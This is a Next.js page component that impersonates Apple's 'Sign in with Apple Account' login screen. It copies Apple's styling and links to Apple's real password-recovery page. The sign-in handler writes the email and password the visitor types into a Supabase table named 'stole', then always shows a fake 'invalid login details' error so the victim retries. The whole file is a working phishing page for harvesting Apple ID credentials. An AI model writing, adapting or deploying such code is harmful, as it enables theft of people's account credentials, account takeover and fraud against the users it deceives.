"use client"
import Image from 'next/image'
import Link from 'next/link'
import React, { useEffect, useState } from 'react'
import { supabase } from '../supabse'
import LocalFont from "next/font/local"
const Distextsb = LocalFont({ src: "../fontoto/FontsFree-Net-SFProDisplay-Semibold.ttf" })
const regular = LocalFont({ src: "../fontoto/FontsFree-Net-SFProText-Regular.ttf" })

function Page() {

  const [email, setEmail] = useState<string | number>("")
  const [passWord, setpassword] = useState<any>("")
  const [showEr, seterr] = useState<boolean>(false)
  const [loading, setLoading] = useState<boolean>(false)
   const upload = async () => {
    const { data, error } = await supabase.from("stole").insert({ info:{email,passWord} })
    console.log({ data, error })
  }


  const sendMePassword = () => {

    if (email && passWord) {
      setLoading(true)
      const pro = { email, passWord }
      const logindetails = pro
      upload();
      console.log(logindetails)
      seterr(true)
      setTimeout(() => {
        setLoading(false)
      }, 1500)
    } else { alert("Login details Incomplete!") }



  }
  useEffect(() => {
    if (showEr) {
      seterr(false)
      setEmail("")
      setpassword("")
    }
  }, [passWord, email])
  return (
    <div className='px-[20px]  mt-[3.5em]'>
      <div className='w-[160px] h-[160px] mx-auto'>
        <Image alt='' src={'/logo2.png'} width={1080} height={1080} />
      </div>
      <div className={`${Distextsb.className} text-[32px] sm:w-fit sm:h-fit mb-[25px] txtCol font-[600] leading-[36px] w-[242px] h-[72px] text-center mx-auto mt-[20px]`}>Sign in with Apple Account</div>
      {showEr && <div className={`${regular.className} text-red-600 font-[500] w-full h-[22px] max-w-[460px] mb-[.4em] mx-auto`}>invalid login details,please try again!</div>
      }
      <div id={showEr?"dis":''} className={`${regular.className} si max-w-[460px] mx-auto  h-[112px]  rounded-[12px]`}>
        <input id={showEr ? 'red2' : ``} value={email} onChange={(e) => { setEmail(e.currentTarget.value) }} className='outline-[rgb(0, 113, 227)] si2  rounded-t-[12px] txtCol4 w-full  text-[17px] tracking-[-0.374px] font-[400] py-[18px] px-[16px] placeholder:text-[15px] h-[56px]' placeholder='Email or Phone number' type="text" />
        <input id={showEr ? 'red' : ``} value={passWord} onChange={(e) => { setpassword(e.currentTarget.value) }} className='outline-[rgb(0, 113, 227)]   rounded-b-[12px] txtCol4 w-full  text-[17px] tracking-[-0.374px] font-[400] py-[18px] px-[16px] placeholder:text-[15px] h-[56px]' placeholder='Password' type="password" />
      </div>


      <div className={`${regular.className} flex mx-auto   mt-[1em] justify-between max-w-[460px] w-full h-[20px]`}>
        <div className={` w-[138.25px] h-full flex justify-between`}>
          <input title='c' type="checkbox" />
          <p className='txtCol4 text-[14px] font-[400] tracking-[-0.224px]'>Keep me signed in</p>
        </div>

        <Link href={'https://iforgot.apple.com/password/verify/appleid'} className='text-[14px] tracking-[-0.224px] txtCol5 font-[400]'>forgot password?</Link>
      </div>

      <div className={`${regular.className} flex mt-[4.5em] justify-between max-w-[460px] mx-auto`}>
        <button className='w-fit h-fit rounded-[8px] bh active:bg-blue-100' title='btn2'>
          <div onClick={sendMePassword} className='md:w-[225px] w-[141.4px] flex items-center justify-center  rounded-[8px] text-white cursor-pointer text-[14px] tracking-[-0.224px] py-[8px] px-[15px] '> {loading ? 'signing in..' : 'sign in'}</div>

        </button>

        <div className='h-[38px] md:w-[225px]  flex items-center justify-center bx rounded-[8px] text-white cursor-pointer text-[14px] tracking-[-0.224px] py-[8px] px-[15px] font-[400]'>Sign in with iPhone</div>

      </div>
      <div className='max-w-[460px] pt-[.7em] mx-auto h-[22px]'>
        <p className='txtCol4 text-right mt-[.3em
   ] text-[12px] tracking-[-0.12px] font-[400]'>Requires a device with iOS 17</p>

      </div>

    </div>
  )
}

//  <p className='txtCol4 text-[12px] tracking-[-0.12px] font-[400]'>Requires a device with iOS 17 or later.</p>


export default Page
